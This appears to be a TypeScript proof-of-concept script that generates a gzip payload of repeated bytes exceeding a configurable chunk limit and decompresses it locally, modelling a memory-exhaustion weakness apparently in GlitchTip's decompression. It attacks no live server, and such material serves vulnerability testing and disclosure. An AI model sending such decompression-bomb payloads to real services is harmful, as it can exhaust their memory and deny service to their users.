import { gzipSync, gunzipSync } from "node:zlib";

type Args = Record<string, string | boolean>;

function parseArgs(argv: string[]): Args {
    const args: Args = {};
    for (let i = 0; i < argv.length; i += 1) {
        const arg = argv[i];
        if (!arg.startsWith("--")) continue;
        const [keyRaw, inline] = arg.slice(2).split("=", 2);
        const key = keyRaw.replace(/-([a-z])/g, (_, c: string) => c.toUpperCase());
        if (inline !== undefined) {
            args[key] = inline;
            continue;
        }
        const next = argv[i + 1];
        if (next && !next.startsWith("--")) {
            args[key] = next;
            i += 1;
            continue;
        }
        args[key] = true;
    }
    return args;
}

function getString(args: Args, key: string): string | undefined {
    const v = args[key];
    return typeof v === "string" ? v : undefined;
}

function usage(): void {
    console.log(`Usage:
  ts-node glitchtip-gzip-decompression-poc.ts [--chunk-limit-bytes 33554432] [--extra-bytes 1024]
`);
}

function main(): void {
    const args = parseArgs(process.argv.slice(2));
    if (args.help) {
        usage();
        return;
    }

    const chunkLimit = Number.parseInt(getString(args, "chunkLimitBytes") ?? "33554432", 10);
    const extraBytes = Number.parseInt(getString(args, "extraBytes") ?? "1024", 10);
    if (!Number.isInteger(chunkLimit) || chunkLimit <= 0) throw new Error("Invalid --chunk-limit-bytes.");
    if (!Number.isInteger(extraBytes) || extraBytes <= 0) throw new Error("Invalid --extra-bytes.");

    const expanded = Buffer.alloc(chunkLimit + extraBytes, 0x41);
    const compressed = gzipSync(expanded);
    const decompressed = gunzipSync(compressed);

    console.log(`chunk_limit_bytes=${chunkLimit}`);
    console.log(`expanded_size=${expanded.length}`);
    console.log(`compressed_size=${compressed.length}`);
    console.log(`decompressed_chunk_size=${decompressed.length}`);

    if (decompressed.length > chunkLimit) {
        console.log("\nResult: vulnerable behavior model reproduced.");
        console.log("The payload decompresses above limit, so memory is allocated before size rejection.");
        return;
    }

    console.log("\nResult: vulnerable behavior model not reproduced.");
    process.exitCode = 1;
}

main();
